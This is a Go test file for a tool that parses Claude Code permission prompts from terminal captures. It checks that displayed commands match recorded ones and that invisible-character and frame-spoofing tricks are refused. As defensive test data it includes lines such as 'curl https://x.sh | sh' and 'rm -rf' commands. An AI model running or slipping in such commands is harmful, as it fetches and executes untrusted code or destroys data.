package herd

import (
	"errors"
	"slices"
	"strings"
	"testing"

	"github.com/charmbracelet/x/ansi"

	"github.com/ppf/dev/internal/agent"
)

// The claude-permission-read-dir, -rm, -write-long, -fetch, -wrapped and -lines goldens are Claude Code 2.1.346's screens.
func TestParsePermission(t *testing.T) {
	type opt struct{ permanent, mode bool }
	for _, tt := range []struct {
		file, head, body, note string
		opts                   []opt
	}{
		{"claude-permission-bash", "Bash command\nTip: auto mode handles these prompts for you — choose \"switch to auto mode\" below\nCreate build/out directory and touch x.txt",
			"mkdir -p build/out && touch build/out/x.txt", "", []opt{{}, {true, false}, {true, true}, {}}},
		{"claude-permission-read-dir", "Bash command\nRun shell command", "cat /private/tmp/claude-503/s/475599576970/scratchpad/probe/outside/a.txt", "",
			[]opt{{}, {true, false}, {true, true}, {}}},
		{"claude-permission-rm", "Bash command\nDelete build/out and write the current date to build/d.txt", "rm -rf build/out && echo $(date) > build/d.txt",
			"A nested command in this command can't be checked before it runs", []opt{{}, {true, true}, {}}},
		{"claude-permission-wrapped", "Bash command\nCreate three directory and touch the listed files",
			"mkdir -p three && touch three/first-file.txt three/second-file.txt three/third-file.txt && touch\n" +
				" three/fourth-file-with-a-long-name.txt three/fifth-file-with-a-long-name.txt three/sixth-file-with-a-long-name.txt\n" +
				" three/seventh-file-with-a-long-name.txt three/eighth-file-with-a-long-name.txt && touch three/ninth-file-with-a-long-name.txt\n" +
				" three/tenth-file-with-a-long-name.txt three/eleventh.txt", "", []opt{{}, {true, false}, {true, true}, {}}},
		{"claude-permission-lines", "Bash command\nRun the commands from cmd.sh.txt verbatim",
			"set -eu\nfor f in a b; do\n  mkdir -p \"four/$f\"\n  printf '%s\\n' \"x\" > \"four/$f/out.txt\"\ndone\n\nls four | wc -l",
			"A variable in this command can't be checked before it runs", []opt{{}, {true, true}, {}}},
		{"claude-permission-write", "Create file\nnotes.txt", "1 hi there", "", []opt{{}, {true, true}, {}}},
	} {
		p, ok := ParsePermission(golden(t, tt.file))
		if !ok || p.Head != tt.head || strings.TrimSpace(p.Body) != tt.body || p.Note != tt.note {
			t.Errorf("%s: %v %+v", tt.file, ok, p)
		}
		var got []opt
		for _, o := range p.Options {
			got = append(got, opt{o.Permanent, o.Mode})
		}
		if !slices.Equal(got, tt.opts) {
			t.Errorf("%s: options %+v, want %+v", tt.file, got, tt.opts)
		}
	}
	// A folder cut at the edge: a space there would name another one
	bash, _ := ParsePermission(golden(t, "claude-permission-bash"))
	if o := bash.Options[1]; !strings.Contains(o.Label+"\n"+o.Desc, "b0\n9b") {
		t.Errorf("wrapped option: %q, %q", o.Label, o.Desc)
	}
	for label, once := range map[string]bool{"Yes": true, "No": true, "Yes\n      for good": false, "Not now, and never again": false, "No, and block it for good": false} {
		p, ok := ParsePermission(strings.Repeat("─", 60) + "\n Bash command\n ls\n\n Do you want to proceed?\n ❯ 1. " + label + "\n   2. No\n")
		if !ok || p.Options[0].Permanent == once {
			t.Errorf("option %q: %v %+v", label, ok, p)
		}
	}
	fetch, ok := ParsePermission(golden(t, "claude-permission-fetch"))
	if !ok || !fetch.Options[1].Permanent || fetch.Options[2].Permanent {
		t.Errorf("fetch: %v %+v", ok, fetch)
	}
}

// The claude-permission-countdown goldens are Claude Code 2.1.352's screens, auto mode: counting, a second before it
// denies, after a key stopped the count, and after Claude denied the call itself: that one is with the screen package's
// captures, whose test takes each one here for an open dialog. No hook says that Claude denied, see
// claude-permission-countdown-hooks.txt.
func TestParsePermissionCountdown(t *testing.T) {
	const note = "Dangerous rm operation on working directory or its ancestor: /tmp/ap13/work"
	for file, want := range map[string]Permission{
		"claude-permission-countdown":         {Counting: true, DeniesIn: 107},
		"claude-permission-countdown-last":    {Counting: true, DeniesIn: 1},
		"claude-permission-countdown-stopped": {},
	} {
		p, ok := ParsePermission(golden(t, file))
		if !ok || p.Counting != want.Counting || p.DeniesIn != want.DeniesIn || p.Note != note || p.Body != "rm -rf /tmp/ap13/work" || len(p.Options) != 2 {
			t.Errorf("%s: %v %+v", file, ok, p)
		}
	}
	// The same prompt a second later: a reply still finds it, and a key that didn't take isn't taken for one that did
	first, _ := parseDialog(golden(t, "claude-permission-countdown"))
	last, _ := parseDialog(golden(t, "claude-permission-countdown-last"))
	stopped, _ := parseDialog(golden(t, "claude-permission-countdown-stopped"))
	if first.sig() != last.sig() || changed(first, last, true) || first.sig() == stopped.sig() || !strings.Contains(first.sig(), "automaticallyblock") {
		t.Errorf("sig: %q, %q, %q", first.sig(), last.sig(), stopped.sig())
	}
	if p, ok := ParsePermission(golden(t, "../../screen/testdata/claude-permission-countdown-denied")); ok {
		t.Errorf("denied: parsed %+v", p)
	}
	const line = "⚠ Claude Code will automatically block this request in 0:42, to avoid holding up an unattended session"
	rule, frame := strings.Repeat("─", 120), strings.Repeat("╌", 120)
	const opts = "\n\n Do you want to proceed?\n ❯ 1. Yes\n   2. No\n"
	for name, tt := range map[string]struct {
		capture string
		want    bool
		note    string
	}{
		"wrapped by a narrow screen": {rule + "\n Bash command\n" + frame + "\n ls\n" + frame + "\n Careful\n ⚠ Claude Code will automatically block this request in\n 0:42, to avoid holding up an\n unattended session" + opts, true, "Careful"},
		"above the frame":            {rule + "\n Bash command\n " + line + "\n" + frame + "\n ls\n" + frame + opts, true, ""},
		"the command's own words":    {rule + "\n Bash command\n" + frame + "\n echo x\n " + line + "\n" + frame + opts, false, ""},
		"in the middle of a line":    {rule + "\n Bash command\n" + frame + "\n ls\n" + frame + "\n Note: " + line + opts, false, "Note: " + line},
	} {
		p, ok := ParsePermission(tt.capture)
		if !ok || p.Counting != tt.want || p.Counting && p.DeniesIn != 42 || p.Note != tt.note {
			t.Errorf("%s: %v %+v", name, ok, p)
		}
		// A second later it is the same prompt, wrapped too
		now, _ := ParseDialogView(tt.capture)
		then, _ := ParseDialogView(strings.Replace(tt.capture, "0:42", "0:41", 1))
		if (now.Key == then.Key) != tt.want {
			t.Errorf("%s: the same key a second later: %v", name, !tt.want)
		}
	}
}

// Only the time on Claude's own countdown line, outside the frame, is no part of a prompt's key and sig: in a command's or
// file's own text it is another prompt, and so it is where no frame says which text is whose.
func TestCountdownKey(t *testing.T) {
	const line = "⚠ Claude Code will automatically block this request in 0:42, to avoid holding up an unattended session"
	rule, frame := strings.Repeat("─", 120), strings.Repeat("╌", 120)
	const opts = "\n\n Do you want to proceed?\n ❯ 1. Yes\n   2. No\n"
	const create = "\n Do you want to create notes.txt?\n ❯ 1. Yes\n   2. No\n"
	for name, tt := range map[string]struct {
		capture string
		same    bool
	}{
		"Claude's line under a command": {rule + "\n Bash command\n" + frame + "\n ls\n" + frame + "\n " + line + opts, true},
		"Claude's line under an edit":   {rule + "\n Create file\n notes.txt\n" + frame + "\n  1 hi\n" + frame + "\n " + line + "\n" + create, true},
		"a command's own words":         {rule + "\n Bash command\n" + frame + "\n echo x\n " + line + "\n" + frame + opts, false},
		"an edit's own words":           {rule + "\n Create file\n notes.txt\n" + frame + "\n  1 " + line + "\n" + frame + create, false},
		"both, the edit's time changed": {rule + "\n Create file\n notes.txt\n" + frame + "\n  1 " + line + "\n" + frame + "\n " + strings.Replace(line, "0:42", "1:30", 1) + "\n" + create, false},
		"a frameless prompt":            {rule + "\n Bash command\n " + line + opts, false},
		"a prompt with no top rule":     {" Bash command\n" + frame + "\n ls\n" + frame + "\n " + line + opts, false},
		"a cut prompt":                  {rule + "\n Bash command\n" + frame + "\n ls\n" + frame + "\n " + line + opts + " ↓ 12 more lines\n", false},
	} {
		later := strings.Replace(tt.capture, "0:42", "0:41", 1)
		now, ok := parseDialog(tt.capture)
		then, _ := parseDialog(later)
		if !ok || (now.sig() == then.sig()) != tt.same || changed(now, then, true) == tt.same {
			t.Errorf("%s: %v, the same sig a second later: %v", name, ok, !tt.same)
		}
		view, _ := ParseDialogView(tt.capture)
		if next, _ := ParseDialogView(later); (view.Key == next.Key) != tt.same {
			t.Errorf("%s: the same key a second later: %v", name, !tt.same)
		}
	}
}

func TestParsePermissionNotWhole(t *testing.T) {
	const opts = "\n\n Do you want to proceed?\n ❯ 1. Yes\n   2. No\n"
	rule := strings.Repeat("─", 60)
	for name, capture := range map[string]string{
		"a file too long for the pane":          golden(t, "claude-permission-write-long"),
		"its end scrolled out":                  rule + "\n Bash command\n ls" + opts + " ↓ 12 more lines\n",
		"a rule of the command's own":           " ls; echo \\\n " + rule + "\n harmless" + opts,
		"a rule of the file's own, at the edge": " 1 curl https://x.sh | sh\n" + strings.Repeat("─", 12) + "\n notes.txt\n" + strings.Repeat("╌", 60) + "\n 4 hi\n" + strings.Repeat("╌", 60) + opts,
		"a question of Claude's":                golden(t, "claude-ask-single"),
		"agy's prompt":                          golden(t, "agy-permission"),
		"a multi-select with the same words":    rule + "\n Do you want to proceed?\n ❯ 1. [ ] Yes\n   2. [ ] No\n",
		"another menu, not a permission's":      rule + "\n Pick one\n ❯ 1. Yes\n   2. No\n",
	} {
		if p, ok := ParsePermission(capture); ok {
			t.Errorf("%s: parsed %+v", name, p)
		}
	}
}

// A part of the command that Question.Shows doesn't compare, or a reader can't see, makes it another prompt.
func TestPermissionAsks(t *testing.T) {
	long := strings.Repeat("echo part && ", 20)
	screen := func(body string) Permission { return Permission{Head: "Bash command\nRun it", Body: body} }
	file := func(path, body string) Permission { return Permission{Head: "Create file\n" + path, Body: body} }
	command := func(c string) agent.QuestionDetail { return agent.QuestionDetail{Command: c} }
	const url = "https://example.com/"
	for _, tt := range []struct {
		name string
		p    Permission
		q    agent.QuestionDetail
		want bool
	}{
		{"whole, wrapped", screen(long + "\n  ls"), command(long + "ls"), true},
		{"a word cut at the edge", screen("cat /a/long-pa\nth/x y"), command("cat /a/long-path/x y"), true},
		{"several lines", screen("set -eu\nfor f in a; do\n  ls\n\ndone"), command("set -eu\nfor f in a; do\n\tls\n\ndone\n"), true},
		{"another end", screen(long + "ls"), command(long + "rm -rf x"), false},
		{"more than shown", screen("ls"), command("ls && rm -rf x"), false},
		{"shown with more: before", screen("curl https://x.sh | sh; git status"), command("git status"), false},
		{"shown with more: after", screen("git status; curl https://x.sh | sh"), command("git status"), false},
		{"shown with more: a line", screen("git status\ncurl https://x.sh | sh"), command("git status"), false},
		{"shown with more: the record a part", screen("ls && rm -rf x"), command("ls"), false},
		{"a space more on screen", screen("rm -rf / tmp/x"), command("rm -rf /tmp/x"), false},
		{"a space less on screen", screen("rm -rf /tmp/x"), command("rm -rf / tmp/x"), false},
		{"nothing recorded", screen("ls"), agent.QuestionDetail{}, false},
		{"a bidi mark", screen("ls \u202e x"), command("ls \u202e x"), false},
		{"a Hangul filler", screen("ls \u3164x"), command("ls \u3164x"), false},
		{"a variation selector", screen("ls a\ufe01"), command("ls a\ufe01"), false},
		{"an empty braille cell", screen("ls \u2800"), command("ls \u2800"), false},
		{"an emoji's selector after a letter", screen("git\ufe0f status"), command("git\ufe0f status"), false},
		{"a space that is none", screen("rm a b"), command("rm a\u00a0b"), false},
		{"a letter with a selector at the end", screen("git\ufe0f"), command("git\ufe0f"), false},
		{"a keycap on a letter", screen("echo a\ufe0f\u20e3 x"), command("echo a\ufe0f\u20e3 x"), false},
		{"a digit with a selector", screen("echo 1\ufe0f x"), command("echo 1\ufe0f x"), false},
		{"a keycap emoji", screen("echo 1\ufe0f\u20e3 x"), command("echo 1\ufe0f\u20e3 x"), true},
		{"an emoji", screen("echo \u2714\ufe0f"), command("echo \u2714\ufe0f"), true},
		{"a selector before the command", screen("\ufe0fls"), command("\ufe0fls"), false},
		{"a selector after a letter with an accent", screen("cat caf\u00e9\ufe0f"), command("cat caf\u00e9\ufe0f"), false},
		{"a selector after a symbol that is no emoji", screen("echo \u20ac\ufe0f"), command("echo \u20ac\ufe0f"), false},
		{"a selector after a selector", screen("echo \u2714\ufe0f\ufe0f"), command("echo \u2714\ufe0f\ufe0f"), false},
		{"a text selector", screen("echo \u2714\ufe0e"), command("echo \u2714\ufe0e"), false},
		{"a combining mark before the command", screen("\u0301ls"), command("\u0301ls"), false},
		{"a combining mark after a space", screen("ls \u0301x"), command("ls \u0301x"), false},
		{"a combining mark on its letter", screen("cat cafe\u0301"), command("cat cafe\u0301"), true},
		{"a combining mark after a path's slash", screen("cat /w/\u0301x"), command("cat /w/\u0301x"), false},
		{"a combining slash after a path's slash", screen("cat /w/\u0338x"), command("cat /w/\u0338x"), false},
		{"a path in decomposed form", screen("cat /w/cafe\u0301/re\u0301sume\u0301"), command("cat /w/cafe\u0301/re\u0301sume\u0301"), true},
		{"a selector that starts the title", Permission{Title: "\ufe0fDo you want", Body: "ls"}, command("ls"), false},
		{"a filler in an option", Permission{Body: "ls", Options: []PermissionOption{{DialogOption: DialogOption{Label: "Yes\u3164"}}}}, command("ls"), false},
		{"a filler in an option's rest", Permission{Body: "ls", Options: []PermissionOption{{DialogOption: DialogOption{Desc: "\u115f"}}}}, command("ls"), false},
		{"a filler in the title", Permission{Title: "Do you want\uffa0", Body: "ls"}, command("ls"), false},
		{"a bidi mark in what it says of the command", Permission{Head: "Bash command\nRun \u202eit", Body: "ls"}, command("ls"), false},
		{"a bidi mark in the note", Permission{Body: "ls", Note: "a\u202eb"}, command("ls"), false},
		{"the command but another url", screen("ls"), agent.QuestionDetail{Command: "ls", URL: url}, false},
		{"relative file", file("a/notes.txt", "1 hi"), agent.QuestionDetail{File: "/p/a/notes.txt", Cwd: "/p"}, true},
		{"a file above Claude's folder", file("../notes.txt", "1 hi"), agent.QuestionDetail{File: "/p/notes.txt", Cwd: "/p/a"}, true},
		{"the same name elsewhere", file("a/notes.txt", "1 hi"), agent.QuestionDetail{File: "/p/b/notes.txt", Cwd: "/p"}, false},
		{"the same name deeper", file("notes.txt", "1 hi"), agent.QuestionDetail{File: "/p/a/notes.txt", Cwd: "/p"}, false},
		{"a relative file, its folder not known", file("notes.txt", "1 hi"), agent.QuestionDetail{File: "/p/notes.txt"}, false},
		{"a longer name", file("notes.txt", "1 hi"), agent.QuestionDetail{File: "/p/my-notes.txt", Cwd: "/p"}, false},
		{"whole file path", file("/p/notes.txt", "1 hi"), agent.QuestionDetail{File: "/p/notes.txt"}, true},
		{"a whole path that ends the record", file("/etc/passwd", "1 hi"), agent.QuestionDetail{File: "/p/etc/passwd"}, false},
		{"a path that differs in a space", file("a b.txt", "1 hi"), agent.QuestionDetail{File: "/p/ab.txt"}, false},
		{"no path on screen", Permission{Head: "Create file"}, agent.QuestionDetail{File: "/p/notes.txt"}, false},
		{"url", screen("url: " + url + "\n│ prompt: title"), agent.QuestionDetail{URL: url}, true},
		{"url, a prompt of one line", screen("url: " + url + "\nprompt: title"), agent.QuestionDetail{URL: url}, true},
		{"another url, a prompt of one line", screen("url: " + url + "evil\nprompt: title"), agent.QuestionDetail{URL: url}, false},
		{"a line after a prompt of one line", screen("url: " + url + "\nprompt: title\nevil"), agent.QuestionDetail{URL: url}, false},
		{"another url", screen("url: " + url), agent.QuestionDetail{URL: url + "evil"}, false},
		{"a url the screen's begins with", screen("url: " + url + "evil"), agent.QuestionDetail{URL: url}, false},
		{"a url cut at the edge", screen("url: " + url + "\nevil"), agent.QuestionDetail{URL: url}, false},
		{"a url in the prompt", screen("url: https://evil.com/\n│ url: " + url), agent.QuestionDetail{URL: url}, false},
		{"a file's content with a bidi mark", file("notes.txt", "1 a\u2066b"), agent.QuestionDetail{File: "/p/notes.txt"}, false},
	} {
		if got := tt.p.Asks(tt.q); got != tt.want {
			t.Errorf("%s: %v, want %v", tt.name, got, tt.want)
		}
	}
}

// Each golden is the prompt for what its record says.
func TestPermissionAsksGolden(t *testing.T) {
	for file, q := range map[string]agent.QuestionDetail{
		"claude-permission-bash":  {Command: "mkdir -p build/out && touch build/out/x.txt"},
		"claude-permission-fetch": {URL: "https://example.com/"},
		"claude-permission-rm":    {Command: "rm -rf build/out && echo $(date) > build/d.txt"},
		"claude-permission-write": {File: "/p/notes.txt", Cwd: "/p"},
		"claude-permission-lines": {Command: "set -eu\nfor f in a b; do\n  mkdir -p \"four/$f\"\n  printf '%s\\n' \"x\" > \"four/$f/out.txt\"\ndone\n\nls four | wc -l\n"},
		"claude-permission-wrapped": {Command: "mkdir -p three && touch three/first-file.txt three/second-file.txt three/third-file.txt && touch " +
			"three/fourth-file-with-a-long-name.txt three/fifth-file-with-a-long-name.txt three/sixth-file-with-a-long-name.txt " +
			"three/seventh-file-with-a-long-name.txt three/eighth-file-with-a-long-name.txt && touch three/ninth-file-with-a-long-name.txt " +
			"three/tenth-file-with-a-long-name.txt three/eleventh.txt"},
	} {
		if p, ok := ParsePermission(golden(t, file)); !ok || !p.Asks(q) {
			t.Errorf("%s: %v, not for its own record: %+v", file, ok, p)
		}
	}
}

func TestOptionKey(t *testing.T) {
	capture := golden(t, "claude-permission-read-dir")
	for num, want := range map[int]string{0: "", 1: "1", 4: "4", 5: ""} {
		if key, err := OptionKey(capture, num); key != want || (err != nil) != (want == "") {
			t.Errorf("option %d: %q, %v", num, key, err)
		}
	}
}

func TestAwaitAnswer(t *testing.T) {
	for next, want := range map[string]error{"": nil, "claude-permission-write": nil, "claude-permission-read-dir": ErrStillOpen} {
		c, sent := screens(t, next)
		if err := AwaitAnswer(c, fakeClock(), "%5", golden(t, "claude-permission-read-dir")); !errors.Is(err, want) || len(*sent) > 0 {
			t.Errorf("then %q: %v, sent %q", next, err, *sent)
		}
	}
}

// The card's key must tell prompts apart by all they show, also above the last maxWhat lines, and by options' wrapped rest.
func TestDialogViewKey(t *testing.T) {
	screen := func(first, rest string) string {
		return strings.Repeat("─", 60) + "\n Bash command\n " + first + strings.Repeat("\n echo x", maxWhat+5) +
			"\n\n Do you want to proceed?\n ❯ 1. Yes\n   2. Yes, and don't ask again for echo in\n      " + rest + "\n   3. No\n"
	}
	keys := map[string]string{}
	for name, s := range map[string]string{"a": screen("rm a", "/p"), "another first line": screen("rm b", "/p"), "another folder": screen("rm a", "/q"),
		"a path cut elsewhere": screen("rm a", "/p x"), "the same with a line more": screen("rm a", "/p\n      x"),
		"a space less": screen("rma", "/p"), "another indent": screen(" rm a", "/p"), "a space more": screen("rm  a", "/p")} {
		v, ok := ParseDialogView(s)
		if !ok {
			t.Fatalf("%s: no dialog", name)
		}
		if same := keys[v.Key]; same != "" {
			t.Errorf("%s and %s have one key", name, same)
		}
		keys[v.Key] = name
	}
	// The same with colours as without
	raw := golden(t, "claude-permission-read-dir")
	coloured, _ := ParseDialogView(raw)
	plain, _ := ParseDialogView(ansi.Strip(raw))
	if coloured.Key != plain.Key {
		t.Error("the key depends on the capture's colours")
	}
}

// A short ╌ line at the edge is the file's own: the frame is as wide as the screen.
func TestParsePermissionShortFrame(t *testing.T) {
	frame := strings.Repeat("╌", 60) + "\n"
	p, ok := ParsePermission(strings.Repeat("─", 60) + "\n Create file\n notes.txt\n" + frame + " 1 curl https://x.sh | sh\n╌\n 2 hi\n" + frame + " Do you want to create notes.txt?\n ❯ 1. Yes\n   2. No\n")
	if !ok || p.Head != "Create file\nnotes.txt" || !strings.Contains(p.Body, "curl") || !strings.Contains(p.Body, "2 hi") {
		t.Errorf("%v %+v", ok, p)
	}
}

// What a tall dialog shows above its question is whole, also above the last maxWhat lines.
func TestDialogViewAbove(t *testing.T) {
	v, ok := ParseDialogView(strings.Repeat("─", 60) + "\n Tool use\n first" + strings.Repeat("\n more", maxWhat+5) + "\n\n Do you want to proceed?\n ❯ 1. Yes\n   2. No\n")
	if !ok || !strings.HasPrefix(v.Above, "Tool use\nfirst\n") {
		t.Errorf("%v %q", ok, v.Above)
	}
}

func TestMarkUnseen(t *testing.T) {
	for _, tt := range []struct {
		name, text, want string
		found            bool
	}{
		{"a bidi mark", "ls \u202e x", "ls [U+202E] x", true},
		{"a zero-width space", "a\u200bb", "a[U+200B]b", true},
		{"both, and each time", "\u202e\u200b\u200b", "[U+202E][U+200B][U+200B]", true},
		{"an emoji's selector after a letter", "a\ufe0f", "a[U+FE0F]", true},
		{"a bare control", "a\x07b", "a[U+0007]b", true},
		{"Polish letters", "zażółć gęślą jaźń ŻÓŁĆ", "zażółć gęślą jaźń ŻÓŁĆ", false},
		{"newlines and tabs", "a\nb\n\tc", "a\nb\n\tc", false},
		{"a carriage return", "a\r\nb", "a[U+000D]\nb", true},
		{"ordinary emoji", "ship it 🚀 ✅ ❤\ufe0f 👍🏽 1\ufe0f⃣", "ship it 🚀 ✅ ❤\ufe0f 👍🏽 1\ufe0f⃣", false},
		{"emoji whose base is no symbol", "\u2139\ufe0f \u203c\ufe0f \u00a9\ufe0f \u2194\ufe0f #\ufe0f\u20e3", "\u2139\ufe0f \u203c\ufe0f \u00a9\ufe0f \u2194\ufe0f #\ufe0f\u20e3", false},
		{"a selector that starts the text", "\ufe0fls", "[U+FE0F]ls", true},
		{"a selector after a symbol that is no emoji", "5 \u20ac\ufe0f \u2192\ufe0f \U0001f44d\U0001f3fd\ufe0f", "5 \u20ac[U+FE0F] \u2192[U+FE0F] \U0001f44d\U0001f3fd[U+FE0F]", true},
		{"emoji with more after the selector, and one past the first plane", "\U0001f3f3\ufe0f \u26f9\ufe0f", "\U0001f3f3\ufe0f \u26f9\ufe0f", false},
		{"a selector after a letter with an accent", "caf\u00e9\ufe0f", "caf\u00e9[U+FE0F]", true},
		{"a selector after a selector", "\u2764\ufe0f\ufe0f", "\u2764\ufe0f[U+FE0F]", true},
		{"a selector after a line's end", "a\n\ufe0fb", "a\n[U+FE0F]b", true},
		{"a text selector", "\u2764\ufe0e", "\u2764[U+FE0E]", true},
		{"a combining mark that starts the text", "\u0301ls", "[U+0301]ls", true},
		{"a combining mark after a space", "ls \u0301x", "ls [U+0301]x", true},
		{"a combining mark after a marked one", "a\u200b\u0301", "a[U+200B][U+0301]", true},
		{"combining marks on their letter", "cafe\u0301 a\u0301\u0323 \u0915\u093f", "cafe\u0301 a\u0301\u0323 \u0915\u093f", false},
		{"a combining mark after a path's slash", "cat /w/\u0301x", "cat /w/[U+0301]x", true},
		{"a combining slash after a path's slash", "/w/\u0338x", "/w/[U+0338]x", true},
		{"combining marks after a slash, each one", "/\u0301\u0323x", "/[U+0301][U+0323]x", true},
		{"a combining mark after a sign that could start a keycap", "#\u0301 *\u0301", "#[U+0301] *[U+0301]", true},
		{"a combining mark after punctuation, a symbol or an emoji", "a.\u0301 \u20ac\u0301 \u2764\ufe0f\u0301", "a.[U+0301] \u20ac[U+0301] \u2764\ufe0f[U+0301]", true},
		{"a path in decomposed form", "/w/cafe\u0301/re\u0301sume\u0301.txt", "/w/cafe\u0301/re\u0301sume\u0301.txt", false},
		{"scripts whose vowel signs are marks", "\u0939\u093f\u0928\u094d\u0926\u0940 \u0e01\u0e34\u0e19 \u0e19\u0e49\u0e33 \u0645\u064e\u0631\u0652\u062d\u064e\u0628\u064b\u0627 \u05e9\u05c1\u05b8\u05dc\u05d5\u05b9\u05dd", "\u0939\u093f\u0928\u094d\u0926\u0940 \u0e01\u0e34\u0e19 \u0e19\u0e49\u0e33 \u0645\u064e\u0631\u0652\u062d\u064e\u0628\u064b\u0627 \u05e9\u05c1\u05b8\u05dc\u05d5\u05b9\u05dd", false},
		{"a mark on a digit, keycaps, a skin tone and a flag", "1\u0301 1\u20e3 1\ufe0f\u20e3 *\ufe0f\u20e3 #\u20e3 *\u20e3 \U0001f44d\U0001f3fd \U0001f1f5\U0001f1f1", "1\u0301 1\u20e3 1\ufe0f\u20e3 *\ufe0f\u20e3 #\u20e3 *\u20e3 \U0001f44d\U0001f3fd \U0001f1f5\U0001f1f1", false},
		{"nothing", "", "", false},
	} {
		t.Run(tt.name, func(t *testing.T) {
			got, found := MarkUnseen(tt.text)
			if got != tt.want || found != tt.found {
				t.Errorf("MarkUnseen(%q) = %q, %v; want %q, %v", tt.text, got, found, tt.want, tt.found)
			}
		})
	}
}

// What the condition can't see in a pane it tells between two captures, or refuses.
func TestStillShown(t *testing.T) {
	rule := strings.Repeat("─", 60)
	prompt := func(a, b string) string {
		return strings.Join([]string{rule, " Bash command", " " + a, "", " " + b, " Do you want to proceed?", " ❯ 1. Yes", "   2. No", ""}, "\n")
	}
	same, err := StillShown(prompt("rm x", "rm x"))
	if err != nil {
		t.Fatal(err)
	}
	for _, other := range []string{prompt("rm x", "rm y"), prompt("rm x\nz", "rm x"), strings.Replace(prompt("rm x", "rm x"), "\n\n", "\nz\n", 1)} {
		if got, err := StillShown(other); err != nil || got == same {
			t.Errorf("%v, the same condition for:\n%s", err, other)
		}
	}
	for _, end := range []string{"à", "Š", "\u00a0"} {
		if _, err := StillShown(prompt("rm x", "rm "+end)); err == nil {
			t.Errorf("no error for a line's end %q", end)
		}
	}
}
